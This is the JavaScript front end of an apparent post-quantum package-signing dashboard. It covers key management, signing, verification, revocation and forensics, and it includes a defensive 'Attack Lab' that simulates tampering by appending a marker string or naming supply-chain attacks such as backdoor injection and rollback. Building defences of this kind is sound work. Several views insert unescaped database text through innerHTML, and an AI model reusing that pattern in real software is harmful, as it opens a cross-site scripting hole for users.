import {
  ALGORITHMS,
  createSampleZipPackage,
  decryptPrivateKeyBundle,
  encryptPrivateKeyBundle,
  generateKeyPair,
  getQuantumReadiness,
  runBenchmarkSuiteAsync,
  signPackage,
  verifyPackageFull
} from './crypto/pqcEngine.js';
import { analyzeTamperXray } from './crypto/tamperXray.js';
import { getSupabaseClient, getSupabaseUrl } from './lib/supabaseClient.js';
import {
  deleteKeyRecord,
  fetchDashboardData,
  fetchProfile,
  removeRevocationRecord,
  saveMigrationPolicy,
  savePublicKeyRecord,
  saveRevocationRecord,
  saveSecurityEvent,
  saveSignedPackageRecord,
  saveVerificationRecord,
  updateKeyStatusRecord
} from './lib/db.js';
import { unzipSync, zipSync } from 'fflate';

const ROUTE_TITLES = {
  '/dashboard': ['Security Overview', 'Real-time post-quantum integrity telemetry & quick actions.'],
  '/dashboard/keys': ['Quantum Key Vault', 'Generate, export (.qpub / PBKDF2+AES-GCM), and manage PQC & classical keys.'],
  '/dashboard/sign': ['Quantum Sign', 'Sign files and ZIP packages with SHA3-256, 64 KB Merkle trees & ML-DSA.'],
  '/dashboard/verify': ['Quantum Verify', '8-step cryptographic, trust, revocation, rollback & policy verification.'],
  '/dashboard/trust': ['Trust & Security Management', 'Trusted public keys, compromised vs. superseded revocations, and LKG rollback guard.'],
  '/dashboard/migration': ['Quantum Migration Guard', 'Evaluate readiness (Vulnerable / Transitional / Quantum-Safe) & enforce PQC policies.'],
  '/dashboard/attack-lab': ['Attack Lab', '10 live supply-chain attack simulations executed on temporary copies.'],
  '/dashboard/analytics': ['Batch & Benchmark Center', 'Multi-file verification with CSV/JSON export and live browser benchmarks.'],
  '/dashboard/tamper-xray': ['Tamper X-Ray Forensics', 'ZIP file map, 64 KB byte-level heatmap, attack classification & signed reports.'],
  '/dashboard/settings': ['Settings', 'Authenticated publisher profile & Supabase configuration status.']
};

const appState = {
  user: null,
  profile: null,
  route: '/dashboard',
  privateKeys: [], // Browser-only! NEVER uploaded to Supabase
  db: { keys: [], signedPackages: [], verifications: [], events: [], policies: [], revocations: [] },
  activePolicy: { policyName: 'Default Policy', requiredAlgorithm: 'ANY', blockClassical: false, requireHybrid: false },
  lastKnownGood: {}, // packageName -> manifest
  signFile: null, // { fileName, fileBytes }
  lastManifest: null,
  verifyFile: null, // { fileName, fileBytes }
  lastVerdict: null,
  lastXray: null,
  batchResults: [],
  benchResults: []
};

function privStorageKey(userId) {
  return `quantumseal_privkeys_${userId}`;
}

function lkgStorageKey(userId) {
  return `quantumseal_lkg_${userId}`;
}

function loadLocalVault() {
  if (!appState.user) return;
  try {
    appState.privateKeys = JSON.parse(localStorage.getItem(privStorageKey(appState.user.id)) || '[]');
    appState.lastKnownGood = JSON.parse(localStorage.getItem(lkgStorageKey(appState.user.id)) || '{}');
  } catch {
    appState.privateKeys = [];
    appState.lastKnownGood = {};
  }
}

function saveLocalPrivKeys() {
  if (!appState.user) return;
  localStorage.setItem(privStorageKey(appState.user.id), JSON.stringify(appState.privateKeys));
}

function saveLocalLkg() {
  if (!appState.user) return;
  localStorage.setItem(lkgStorageKey(appState.user.id), JSON.stringify(appState.lastKnownGood));
}

function getRevokedMap() {
  const map = {};
  for (const r of appState.db.revocations) {
    map[r.key_id] = { reason: r.reason, revocationType: r.revocation_type, revokedAt: r.revoked_at };
  }
  return map;
}

function getTrustedKeysList() {
  // Combine Supabase crypto_keys + local keys
  const merged = new Map();
  for (const k of appState.db.keys) {
    merged.set(k.key_id, {
      keyId: k.key_id,
      label: k.label,
      algorithm: k.algorithm,
      publicKeyHex: k.public_key,
      fingerprint: k.fingerprint,
      trusted: k.trusted,
      status: k.status
    });
  }
  for (const lk of appState.privateKeys) {
    if (!merged.has(lk.keyId)) merged.set(lk.keyId, lk);
  }
  return [...merged.values()];
}

function getCurrentRouteFromHash() {
  const raw = window.location.hash.replace(/^#/, '') || '/dashboard';
  return ROUTE_TITLES[raw] ? raw : '/dashboard';
}

function navigate(route) {
  const target = ROUTE_TITLES[route] ? route : '/dashboard';
  appState.route = target;
  if (window.location.hash !== `#${target}`) window.location.hash = `#${target}`;

  document.querySelectorAll('.qs-nav-item[data-route]').forEach((btn) => {
    btn.classList.toggle('is-active', btn.dataset.route === target);
  });
  document.querySelectorAll('.app-panel[data-view]').forEach((sec) => {
    sec.classList.toggle('is-active', sec.dataset.view === target);
  });

  const [title, sub] = ROUTE_TITLES[target];
  const routeIndex = Object.keys(ROUTE_TITLES).indexOf(target) + 1;
  const eyebrowEl = document.getElementById('qs-section-eyebrow');
  if (eyebrowEl) {
    eyebrowEl.textContent = `SECTION ${String(routeIndex).padStart(2, '0')} · ${title.toUpperCase()}`;
  }
  document.getElementById('qs-view-title').textContent =
    target === '/dashboard' && appState.profile?.full_name
      ? `Welcome back, ${appState.profile.full_name}`
      : title;
  document.getElementById('qs-view-sub').textContent = sub;
  const backBtn = document.getElementById('btn-back-dashboard');
  if (backBtn) backBtn.hidden = target === '/dashboard';
  document.getElementById('qs-sidebar')?.classList.remove('is-open');
  window.scrollTo({ top: 0, behavior: 'instant' });
}

window.addEventListener('hashchange', () => navigate(getCurrentRouteFromHash()));

document.getElementById('btn-back-dashboard')?.addEventListener('click', () => navigate('/dashboard'));
document.getElementById('btn-toggle-sidebar')?.addEventListener('click', () => {
  const layout = document.getElementById('qs-app-root');
  const btn = document.getElementById('btn-toggle-sidebar');
  if (!layout || !btn) return;
  const collapsed = layout.classList.toggle('is-sidebar-collapsed');
  btn.textContent = collapsed ? 'Show Sidebar' : 'Collapse Sidebar';
});

document.querySelectorAll('.qs-nav-item[data-route]').forEach((btn) => {
  btn.addEventListener('click', () => navigate(btn.dataset.route));
});
document.querySelectorAll('[data-nav-go]').forEach((btn) => {
  btn.addEventListener('click', () => navigate(btn.dataset.navGo));
});
document.getElementById('btn-mobile-sidebar')?.addEventListener('click', () => {
  document.getElementById('qs-sidebar')?.classList.toggle('is-open');
});

async function refreshFromSupabase() {
  if (!appState.user) return;
  appState.db = await fetchDashboardData(appState.user.id);
  if (appState.db.policies.length > 0) {
    const p = appState.db.policies[0];
    appState.activePolicy = {
      policyName: p.policy_name,
      requiredAlgorithm: p.required_algorithm,
      blockClassical: p.block_classical,
      requireHybrid: p.require_hybrid
    };
  }
  renderAll();
}

function renderOverview() {
  const signed = appState.db.signedPackages.length;
  const verified = appState.db.verifications.length;
  const threats = appState.db.verifications.filter((v) => v.verdict !== 'AUTHENTIC').length;
  const activeKeys = appState.db.keys.filter((k) => k.status === 'active').length || appState.privateKeys.length;

  document.querySelector('[data-stat-signed]').textContent = String(signed);
  document.querySelector('[data-stat-verified]').textContent = String(verified);
  document.querySelector('[data-stat-threats]').textContent = String(threats);
  document.querySelector('[data-stat-keys]').textContent = String(activeKeys);

  const verList = document.getElementById('overview-verifications');
  verList.innerHTML = appState.db.verifications.slice(0, 5).map((v) => `
    <div class="key-item">
      <div class="key-item-top">
        <strong>${v.package_name} ${v.version ? `v${v.version}` : ''}</strong>
        <span class="badge ${v.verdict === 'AUTHENTIC' ? 'badge--ok' : 'badge--bad'}">${v.verdict}</span>
      </div>
      <div style="font-size:12.5px;color:var(--muted);">${v.algorithm} · ${new Date(v.created_at).toLocaleString()}</div>
    </div>
  `).join('') || '<p class="card-desc">No verifications recorded yet in Supabase.</p>';

  const pqcSigned = appState.db.signedPackages.filter((p) => ALGORITHMS[p.algorithm]?.quantumSafe && !p.hybrid_algorithm).length;
  const hybridSigned = appState.db.signedPackages.filter((p) => Boolean(p.hybrid_algorithm)).length;
  const classicSigned = appState.db.signedPackages.filter((p) => !ALGORITHMS[p.algorithm]?.quantumSafe).length;
  document.getElementById('overview-readiness').textContent =
    `Quantum-Safe (PQC): ${pqcSigned} | Transitional (Hybrid): ${hybridSigned} | Vulnerable (Classical): ${classicSigned} | Policy: ${appState.activePolicy.policyName}`;

  const evtList = document.getElementById('overview-events');
  evtList.innerHTML = appState.db.events.slice(0, 5).map((e) => `
    <div class="key-item">
      <div class="key-item-top">
        <strong>${e.event_type}</strong>
        <span class="badge ${e.severity === 'CRITICAL' || e.severity === 'HIGH' ? 'badge--bad' : 'badge--pq'}">${e.severity}</span>
      </div>
      <div style="font-size:12.5px;color:var(--muted);">${e.description}</div>
    </div>
  `).join('') || '<p class="card-desc">No security events logged yet.</p>';
}

function renderKeyVault() {
  const keys = getTrustedKeysList();
  const revMap = getRevokedMap();

  // Sign key select (only keys with private key locally)
  const signSelect = document.getElementById('sign-key-select');
  signSelect.innerHTML = appState.privateKeys.map((k) => {
    const rev = revMap[k.keyId] ? ' [REVOKED]' : '';
    return `<option value="${k.keyId}">${k.label} (${k.algorithm})${rev}</option>`;
  }).join('') || '<option value="">Generate a key in Quantum Key Vault first</option>';

  const kvList = document.getElementById('kv-list');
  kvList.innerHTML = keys.map((k) => {
    const hasPriv = appState.privateKeys.some((pk) => pk.keyId === k.keyId);
    const isRev = Boolean(revMap[k.keyId]) || k.status === 'revoked';
    return `
      <div class="key-item">
        <div class="key-item-top">
          <div>
            <strong>${k.label}</strong>
            <div style="font-size:12px;color:var(--muted);">${k.keyId} · FP: ${k.fingerprint || '—'}</div>
          </div>
          <div class="btn-row">
            <span class="badge ${ALGORITHMS[k.algorithm]?.quantumSafe ? 'badge--pq' : 'badge--classic'}">${k.algorithm}</span>
            <span class="badge ${isRev ? 'badge--bad' : 'badge--ok'}">${isRev ? 'REVOKED' : 'ACTIVE'}</span>
            ${hasPriv ? '<span class="badge badge--ok">Local Private Key</span>' : '<span class="badge">Public Only</span>'}
          </div>
        </div>
        <div class="btn-row">
          <button type="button" class="btn btn--sm" data-dl-qpub="${k.keyId}">Download .qpub</button>
          ${hasPriv ? `<button type="button" class="btn btn--sm btn--indigo" data-dl-enc="${k.keyId}">Export Encrypted Private Key</button>` : ''}
          <button type="button" class="btn btn--sm" data-toggle-trust="${k.keyId}">${k.trusted !== false ? 'Untrust' : 'Add to Trust Store'}</button>
          <button type="button" class="btn btn--sm btn--danger" data-del-key="${k.keyId}">Delete</button>
        </div>
      </div>
    `;
  }).join('') || '<p class="card-desc">No keys yet. Generate an ML-DSA-65 key above.</p>';

  kvList.querySelectorAll('[data-dl-qpub]').forEach((btn) => {
    btn.addEventListener('click', () => {
      const k = keys.find((x) => x.keyId === btn.dataset.dlQpub);
      if (!k) return;
      downloadJson(`${k.keyId}.qpub.json`, {
        format: 'quantumseal-qpub-v1',
        keyId: k.keyId,
        label: k.label,
        algorithm: k.algorithm,
        fingerprint: k.fingerprint,
        publicKey: k.publicKeyHex
      });
    });
  });

  kvList.querySelectorAll('[data-dl-enc]').forEach((btn) => {
    btn.addEventListener('click', async () => {
      const pk = appState.privateKeys.find((x) => x.keyId === btn.dataset.dlEnc);
      if (!pk) return;
      const pw = window.prompt('Enter encryption password (min 6 chars) for PBKDF2-SHA256 + AES-256-GCM:');
      if (!pw) return;
      try {
        const enc = await encryptPrivateKeyBundle(pk, pw);
        downloadJson(`${pk.keyId}.qkey.enc.json`, enc);
      } catch (err) {
        alert(err.message);
      }
    });
  });

  kvList.querySelectorAll('[data-toggle-trust]').forEach((btn) => {
    btn.addEventListener('click', async () => {
      const k = keys.find((x) => x.keyId === btn.dataset.toggleTrust);
      if (!k) return;
      const nextTrust = k.trusted === false;
      await updateKeyStatusRecord(appState.user.id, k.keyId, { trusted: nextTrust });
      const local = appState.privateKeys.find((x) => x.keyId === k.keyId);
      if (local) { local.trusted = nextTrust; saveLocalPrivKeys(); }
      await refreshFromSupabase();
    });
  });

  kvList.querySelectorAll('[data-del-key]').forEach((btn) => {
    btn.addEventListener('click', async () => {
      const id = btn.dataset.delKey;
      if (!window.confirm(`Delete key ${id}? This cannot be undone.`)) return;
      appState.privateKeys = appState.privateKeys.filter((x) => x.keyId !== id);
      saveLocalPrivKeys();
      await deleteKeyRecord(appState.user.id, id);
      await refreshFromSupabase();
    });
  });
}

function renderTrust() {
  const keys = getTrustedKeysList();
  const revMap = getRevokedMap();

  document.getElementById('trust-keys-list').innerHTML = keys.map((k) => `
    <div class="key-item">
      <div class="key-item-top">
        <strong>${k.label} (${k.algorithm})</strong>
        <span class="badge ${k.trusted !== false && !revMap[k.keyId] ? 'badge--ok' : 'badge--bad'}">
          ${revMap[k.keyId] ? 'REVOKED' : k.trusted !== false ? 'TRUSTED' : 'UNTRUSTED'}
        </span>
      </div>
      <div style="font-size:12px;color:var(--muted);">${k.keyId} · ${k.fingerprint}</div>
    </div>
  `).join('') || '<p class="card-desc">No keys registered.</p>';

  document.getElementById('rev-key-select').innerHTML = keys.map((k) => `<option value="${k.keyId}">${k.label} (${k.keyId})</option>`).join('');

  document.getElementById('trust-revocations-list').innerHTML = appState.db.revocations.map((r) => `
    <div class="key-item">
      <div class="key-item-top">
        <strong>${r.key_id}</strong>
        <span class="badge badge--revoked">${(r.revocation_type || 'compromised').toUpperCase()}</span>
      </div>
      <div style="font-size:12.5px;color:var(--muted);">${r.reason} · ${new Date(r.revoked_at).toLocaleString()}</div>
      <button type="button" class="btn btn--sm" data-restore-rev="${r.key_id}">Restore Key</button>
    </div>
  `).join('') || '<p class="card-desc">No revoked keys.</p>';

  document.querySelectorAll('[data-restore-rev]').forEach((btn) => {
    btn.addEventListener('click', async () => {
      await removeRevocationRecord(appState.user.id, btn.dataset.restoreRev);
      await refreshFromSupabase();
    });
  });

  const lkgEntries = Object.values(appState.lastKnownGood);
  document.getElementById('trust-lkg-list').innerHTML = lkgEntries.map((m) => `
    <div class="key-item">
      <div class="key-item-top">
        <strong>${m.packageName} v${m.version}</strong>
        <span class="badge badge--pq">${m.algorithm}</span>
      </div>
      <div style="font-size:12px;color:var(--muted);">Key: ${m.keyId} · Hash: ${m.fileHash.slice(0, 24)}…</div>
    </div>
  `).join('') || '<p class="card-desc">Verify an authentic package to record its Last-Known-Good manifest.</p>';
}

function renderMigration() {
  const pkgs = appState.db.signedPackages;
  const counts = { 'QUANTUM-SAFE': 0, TRANSITIONAL: 0, VULNERABLE: 0 };
  for (const p of pkgs) counts[getQuantumReadiness(p.algorithm, p.hybrid_algorithm)]++;
  document.getElementById('mig-assessment-box').textContent =
    `QUANTUM-SAFE: ${counts['QUANTUM-SAFE']} | TRANSITIONAL (Hybrid): ${counts.TRANSITIONAL} | VULNERABLE (Classical): ${counts.VULNERABLE}\nActive Policy: ${appState.activePolicy.policyName} (Required: ${appState.activePolicy.requiredAlgorithm}, Block Classical: ${appState.activePolicy.blockClassical})`;
  document.getElementById('mig-policy-name').value = appState.activePolicy.policyName;
  document.getElementById('mig-req-algo').value = appState.activePolicy.requiredAlgorithm || 'ANY';
  document.getElementById('mig-block-classical').checked = Boolean(appState.activePolicy.blockClassical);
  document.getElementById('mig-require-hybrid').checked = Boolean(appState.activePolicy.requireHybrid);
}

function renderXray() {
  const xr = appState.lastXray;
  const sevBox = document.getElementById('xray-severity-badge');
  const clsBox = document.getElementById('xray-classifications');
  const heatBox = document.getElementById('xray-heatmap');
  const chunkDetail = document.getElementById('xray-chunk-detail');
  const zipTree = document.getElementById('xray-zip-tree');
  const lkgBox = document.getElementById('xray-lkg-box');

  if (!xr) {
    sevBox.innerHTML = '';
    clsBox.innerHTML = '<p class="card-desc">No forensic analysis yet. Verify a modified file or run an Attack Lab simulation.</p>';
    heatBox.innerHTML = '';
    zipTree.innerHTML = '';
    return;
  }

  const sevCls = xr.severity === 'CRITICAL' || xr.severity === 'HIGH' ? 'badge--bad' : xr.severity === 'MEDIUM' ? 'badge--revoked' : 'badge--ok';
  sevBox.innerHTML = `<span class="badge ${sevCls}">SEVERITY: ${xr.severity}</span> <span class="badge badge--pq">${xr.packageName} v${xr.version}</span>`;

  clsBox.innerHTML = `
    <div class="key-item">
      <strong>Detected Classifications: ${xr.classifications.join(', ')}</strong>
      <ul style="margin:6px 0 0;padding-left:18px;font-size:13px;color:var(--muted);">
        ${xr.evidence.map((e) => `<li>${e}</li>`).join('')}
      </ul>
    </div>
  `;

  lkgBox.textContent = xr.lkgDiff
    ? `Trusted: v${xr.lkgDiff.trustedVersion} (${xr.lkgDiff.trustedAlgorithm}, ${xr.lkgDiff.trustedKeyId}) -> Received: v${xr.lkgDiff.receivedVersion} (${xr.lkgDiff.receivedAlgorithm}, ${xr.lkgDiff.receivedKeyId})`
    : 'No prior Last-Known-Good manifest recorded for this package.';

  heatBox.innerHTML = xr.heatmap.map((c) => `
    <button type="button" class="xray-chunk-cell is-${c.state}" data-chunk-idx="${c.index}" title="${c.hexRange} (${c.state})">${c.index}</button>
  `).join('');

  const showChunk = (idx) => {
    const c = xr.heatmap[idx];
    if (!c) return;
    chunkDetail.textContent = `Chunk #${c.index} [${c.hexRange}] · State: ${c.state.toUpperCase()}\nExpected SHA3-256: ${c.expectedHash || 'NONE (appended)'}\nActual SHA3-256:   ${c.actualHash || 'MISSING'}`;
  };
  heatBox.querySelectorAll('[data-chunk-idx]').forEach((btn) => {
    btn.addEventListener('click', () => showChunk(Number(btn.dataset.chunkIdx)));
  });
  if (xr.heatmap.length > 0) showChunk(xr.heatmap.find((c) => c.state !== 'unchanged')?.index ?? 0);

  if (!xr.zipDiff) {
    zipTree.innerHTML = '<p class="card-desc">Single binary/text file (not a ZIP archive).</p>';
  } else {
    const sections = [
      ['Modified Files', xr.zipDiff.modified.map((f) => `${f.name} (${f.expectedSize} B -> ${f.actualSize} B)`), 'badge--bad'],
      ['Added Files', xr.zipDiff.added.map((f) => `${f.name} (${f.size} B)`), 'badge--revoked'],
      ['Removed Files', xr.zipDiff.removed.map((f) => `${f.name}`), 'badge--bad'],
      ['Unchanged Files', xr.zipDiff.unchanged.map((f) => `${f.name} (${f.size} B)`), 'badge--ok']
    ];
    zipTree.innerHTML = sections.map(([label, items, badge]) => `
      <details class="key-item" ${items.length && badge !== 'badge--ok' ? 'open' : ''}>
        <summary style="cursor:pointer;font-weight:600;">${label} <span class="badge ${badge}">${items.length}</span></summary>
        <div class="mono-block" style="margin-top:8px;">${items.length ? items.join('\n') : 'None'}</div>
      </details>
    `).join('');
  }
}

function renderAll() {
  renderOverview();
  renderKeyVault();
  renderTrust();
  renderMigration();
  renderXray();
  document.getElementById('settings-info').textContent =
    `User: ${appState.profile?.full_name || '—'} (${appState.user?.email || '—'})\nUser ID: ${appState.user?.id || '—'}\nSupabase URL: ${getSupabaseUrl() || 'Not set'}\nNote: Private cryptographic keys stay strictly in browser storage and are never uploaded to Supabase.`;
}

function downloadJson(filename, obj) {
  const blob = new Blob([JSON.stringify(obj, null, 2)], { type: 'application/json' });
  const a = document.createElement('a');
  a.href = URL.createObjectURL(blob);
  a.download = filename;
  a.click();
  URL.revokeObjectURL(a.href);
}

// === Event Handlers ===
document.getElementById('btn-kv-generate').addEventListener('click', async () => {
  const algo = document.getElementById('kv-algo').value;
  const label = document.getElementById('kv-label').value.trim();
  const btn = document.getElementById('btn-kv-generate');
  btn.disabled = true;
  btn.textContent = 'Generating…';
  try {
    const kp = await generateKeyPair(algo, label);
    appState.privateKeys.unshift(kp);
    saveLocalPrivKeys();
    await savePublicKeyRecord(appState.user.id, kp);
    document.getElementById('kv-label').value = '';
    await refreshFromSupabase();
  } catch (err) {
    alert(err.message);
  } finally {
    btn.disabled = false;
    btn.textContent = 'Generate Key Pair';
  }
});

document.getElementById('btn-kv-import').addEventListener('click', async () => {
  const file = document.getElementById('kv-import-file').files?.[0];
  if (!file) return alert('Select a .qpub or .qkey.enc.json file.');
  const pw = document.getElementById('kv-import-pass').value;
  try {
    const parsed = JSON.parse(await file.text());
    if (parsed.format === 'quantumseal-encrypted-key-v1') {
      const kp = await decryptPrivateKeyBundle(parsed, pw);
      appState.privateKeys.unshift(kp);
      saveLocalPrivKeys();
      await savePublicKeyRecord(appState.user.id, kp);
      alert(`Encrypted private key ${kp.keyId} imported.`);
    } else if (parsed.publicKey) {
      await savePublicKeyRecord(appState.user.id, {
        keyId: parsed.keyId || `QS-IMPORT-${Date.now()}`,
        label: parsed.label || 'Imported Public Key',
        algorithm: parsed.algorithm || 'ML-DSA-65',
        fingerprint: parsed.fingerprint || '',
        publicKeyHex: parsed.publicKey,
        standard: ALGORITHMS[parsed.algorithm]?.standard || 'Imported',
        quantumSafe: Boolean(ALGORITHMS[parsed.algorithm]?.quantumSafe)
      });
      alert('Public key added to Trust Store.');
    }
    await refreshFromSupabase();
  } catch (err) {
    alert(`Import failed: ${err.message}`);
  }
});

document.getElementById('btn-sign-load-zip').addEventListener('click', () => {
  appState.signFile = createSampleZipPackage();
  document.getElementById('sign-file-meta').textContent = `Loaded sample ZIP: ${appState.signFile.fileName} (${appState.signFile.fileBytes.length} bytes)`;
});

document.getElementById('sign-file-input').addEventListener('change', async (e) => {
  const f = e.target.files?.[0];
  if (!f) return;
  appState.signFile = { fileName: f.name, fileBytes: new Uint8Array(await f.arrayBuffer()) };
  document.getElementById('sign-file-meta').textContent = `Selected: ${f.name} (${appState.signFile.fileBytes.length.toLocaleString()} bytes)`;
});

document.getElementById('btn-sign-execute').addEventListener('click', async () => {
  if (!appState.signFile) appState.signFile = createSampleZipPackage();
  const keyId = document.getElementById('sign-key-select').value;
  const kp = appState.privateKeys.find((k) => k.keyId === keyId);
  if (!kp) return alert('Generate a signing key pair in Quantum Key Vault first.');

  let hybridKp = null;
  if (document.getElementById('sign-hybrid-toggle').checked) {
    hybridKp = appState.privateKeys.find((k) => k.algorithm === 'Ed25519') || (await generateKeyPair('Ed25519', 'Hybrid Co-Signer'));
  }

  const manifest = await signPackage({
    fileName: appState.signFile.fileName,
    fileBytes: appState.signFile.fileBytes,
    packageName: document.getElementById('sign-pkg-name').value.trim() || appState.signFile.fileName,
    version: document.getElementById('sign-pkg-version').value.trim() || '1.0.0',
    signerName: appState.profile?.full_name || appState.user.email,
    signerEmail: appState.user.email,
    keyPair: kp,
    hybridKeyPair: hybridKp
  });

  appState.lastManifest = manifest;
  document.getElementById('sign-result-summary').textContent =
    `Signed ${manifest.fileName} (${manifest.fileSize} B) in ${manifest.signMs} ms\nSHA3-256: ${manifest.fileHash}\nMerkle Root: ${manifest.merkleRoot}\nChunks: ${manifest.chunkHashes.length} | ZIP entries: ${manifest.zipEntries ? manifest.zipEntries.length : 'N/A'}`;
  document.getElementById('sign-manifest-json').value = JSON.stringify(manifest, null, 2);

  await saveSignedPackageRecord(appState.user.id, manifest);
  await refreshFromSupabase();
});

document.getElementById('btn-sign-download').addEventListener('click', () => {
  if (!appState.lastManifest) return alert('Sign a package first.');
  downloadJson(`${appState.lastManifest.packageName}-${appState.lastManifest.version}.qseal`, appState.lastManifest);
});

document.getElementById('btn-sign-to-verify').addEventListener('click', () => {
  if (!appState.lastManifest || !appState.signFile) return alert('Sign a package first.');
  appState.verifyFile = { fileName: appState.signFile.fileName, fileBytes: new Uint8Array(appState.signFile.fileBytes) };
  document.getElementById('verify-file-meta').textContent = `Loaded: ${appState.verifyFile.fileName} (${appState.verifyFile.fileBytes.length} bytes)`;
  document.getElementById('verify-manifest-json').value = JSON.stringify(appState.lastManifest, null, 2);
  navigate('/dashboard/verify');
});

document.getElementById('verify-file-input').addEventListener('change', async (e) => {
  const f = e.target.files?.[0];
  if (!f) return;
  appState.verifyFile = { fileName: f.name, fileBytes: new Uint8Array(await f.arrayBuffer()) };
  document.getElementById('verify-file-meta').textContent = `Uploaded: ${f.name} (${appState.verifyFile.fileBytes.length.toLocaleString()} bytes)`;
});

document.getElementById('verify-manifest-file').addEventListener('change', async (e) => {
  const f = e.target.files?.[0];
  if (!f) return;
  document.getElementById('verify-manifest-json').value = await f.text();
});

async function executeVerify(autoOpenXray = true) {
  if (!appState.verifyFile) return alert('Upload or send a package to verify.');
  let manifest;
  try {
    manifest = JSON.parse(document.getElementById('verify-manifest-json').value);
  } catch {
    return alert('Invalid .qseal JSON manifest.');
  }

  const lkg = appState.lastKnownGood[manifest.packageName] || null;
  const res = await verifyPackageFull({
    fileBytes: appState.verifyFile.fileBytes,
    manifest,
    trustedKeys: getTrustedKeysList(),
    revokedKeys: getRevokedMap(),
    lastKnownGood: lkg,
    policy: appState.activePolicy
  });

  appState.lastVerdict = res;
  const banner = document.getElementById('verify-banner');
  banner.className = `verify-banner ${res.ok ? 'is-authentic' : res.verdict === 'MODIFIED' ? 'is-modified' : 'is-warning'}`;
  const badge = document.getElementById('verify-verdict-badge');
  badge.className = `badge ${res.ok ? 'badge--ok' : 'badge--bad'}`;
  badge.textContent = res.verdict;
  document.getElementById('verify-verdict-title').textContent = res.verdict;
  document.getElementById('verify-verdict-desc').textContent = res.explanation;
  document.getElementById('verify-meta-block').textContent =
    `Signer: ${res.signerName} | Algorithm: ${res.algorithm} | Key ID: ${res.keyId}\nSigned: ${res.signingTime} | Readiness: ${res.quantumReadiness} | Time: ${res.verifyMs} ms`;
  document.getElementById('verify-checks-list').innerHTML = res.checks.map((c) => `
    <div class="key-item" style="padding:10px 12px;">
      <div class="key-item-top">
        <strong>${c.step}</strong>
        <span class="badge ${c.pass ? 'badge--ok' : 'badge--bad'}">${c.pass ? 'PASS' : 'FAIL'}</span>
      </div>
      <div style="font-size:12.5px;color:var(--muted);">${c.detail}</div>
    </div>
  `).join('');

  if (res.ok) {
    appState.lastKnownGood[manifest.packageName] = manifest;
    saveLocalLkg();
  }

  appState.lastXray = analyzeTamperXray({
    fileBytes: appState.verifyFile.fileBytes,
    manifest,
    verdictResult: res,
    lastKnownGood: lkg
  });
  document.getElementById('btn-verify-open-xray').hidden = false;

  await saveVerificationRecord(appState.user.id, {
    packageName: manifest.packageName,
    version: manifest.version,
    verdict: res.verdict,
    algorithm: res.algorithm,
    keyId: res.keyId,
    quantumReadiness: res.quantumReadiness,
    details: res.explanation
  });

  if (!res.ok) {
    await saveSecurityEvent(appState.user.id, {
      eventType: res.verdict,
      severity: appState.lastXray.severity,
      description: `${manifest.packageName}: ${res.explanation}`
    });
  }
  await refreshFromSupabase();

  if (res.verdict === 'MODIFIED' && autoOpenXray) {
    navigate('/dashboard/tamper-xray');
  }
}

document.getElementById('btn-verify-run').addEventListener('click', () => executeVerify(true));
document.getElementById('btn-verify-open-xray').addEventListener('click', () => navigate('/dashboard/tamper-xray'));
document.getElementById('btn-verify-tamper-copy').addEventListener('click', () => {
  if (!appState.verifyFile) return alert('Load a package first.');
  const copy = new Uint8Array(appState.verifyFile.fileBytes.length + 128);
  copy.set(appState.verifyFile.fileBytes, 0);
  copy.set(new TextEncoder().encode('\n#MALICIOUS_APPENDED_PAYLOAD'), appState.verifyFile.fileBytes.length);
  appState.verifyFile.fileBytes = copy;
  document.getElementById('verify-file-meta').textContent = `Modified copy: ${appState.verifyFile.fileName} (${copy.length} B)`;
  executeVerify(true);
});

// Revocation
document.getElementById('btn-rev-submit').addEventListener('click', async () => {
  const keyId = document.getElementById('rev-key-select').value;
  const revocationType = document.getElementById('rev-type-select').value;
  const reason = document.getElementById('rev-reason-input').value.trim() || 'Revoked by administrator';
  if (!keyId) return;
  await saveRevocationRecord(appState.user.id, { keyId, reason, revocationType });
  await saveSecurityEvent(appState.user.id, {
    eventType: 'KEY_REVOKED',
    severity: revocationType === 'compromised' ? 'CRITICAL' : 'MEDIUM',
    description: `Key ${keyId} revoked (${revocationType}): ${reason}`
  });
  await refreshFromSupabase();
});

// Migration Guard
document.getElementById('btn-mig-save').addEventListener('click', async () => {
  appState.activePolicy = {
    policyName: document.getElementById('mig-policy-name').value.trim() || 'PQC Policy',
    requiredAlgorithm: document.getElementById('mig-req-algo').value,
    blockClassical: document.getElementById('mig-block-classical').checked,
    requireHybrid: document.getElementById('mig-require-hybrid').checked
  };
  await saveMigrationPolicy(appState.user.id, appState.activePolicy);
  await refreshFromSupabase();
  alert('Migration Guard policy saved.');
});

document.getElementById('btn-mig-upgrade').addEventListener('click', async () => {
  if (!appState.signFile) appState.signFile = createSampleZipPackage();
  let pqKey = appState.privateKeys.find((k) => k.algorithm === 'ML-DSA-65');
  if (!pqKey) {
    pqKey = await generateKeyPair('ML-DSA-65', 'Migration Upgrade PQC Key');
    appState.privateKeys.unshift(pqKey);
    await savePublicKeyRecord(appState.user.id, pqKey);
  }
  let clKey = appState.privateKeys.find((k) => k.algorithm === 'Ed25519');
  if (!clKey) {
    clKey = await generateKeyPair('Ed25519', 'Migration Hybrid Co-Signer');
    appState.privateKeys.unshift(clKey);
    await savePublicKeyRecord(appState.user.id, clKey);
  }
  saveLocalPrivKeys();
  const upgraded = await signPackage({
    fileName: appState.signFile.fileName,
    fileBytes: appState.signFile.fileBytes,
    packageName: appState.lastManifest?.packageName || 'quantumseal-cli',
    version: appState.lastManifest?.version || '2.4.0',
    signerName: appState.profile?.full_name || appState.user.email,
    keyPair: pqKey,
    hybridKeyPair: clKey
  });
  appState.lastManifest = upgraded;
  await saveSignedPackageRecord(appState.user.id, upgraded);
  await refreshFromSupabase();
  alert('Manifest upgraded to Hybrid (ML-DSA-65 + Ed25519) TRANSITIONAL mode!');
});

// === 10 Attack Lab Simulations ===
const ATTACK_SCENARIOS = [
  ['bit-flip', '1. Bit Flip Attack', 'Flips 1 bit inside the signed ZIP payload'],
  ['inject-file', '2. Malicious File Injection', 'Adds an unauthorized backdoor.sh inside the ZIP'],
  ['install-hook', '3. Install-hook Tampering', 'Alters package.json postinstall script'],
  ['append-payload', '4. Appended Payload', 'Appends trailing shellcode bytes past EOF'],
  ['sig-forgery', '5. Signature Forgery', 'Corrupts ML-DSA signature bytes'],
  ['manifest-mod', '6. Manifest Modification', 'Tampers version field inside .qseal manifest'],
  ['attacker-resign', '7. Attacker Re-signing', 'Re-signs modified ZIP with untrusted attacker key'],
  ['revoked-key', '8. Stolen / Revoked Key', 'Verifies package signed by a revoked key'],
  ['rollback', '9. Downgrade Attack', 'Attempts to install v1.0.0 when v2.4.0 is LKG'],
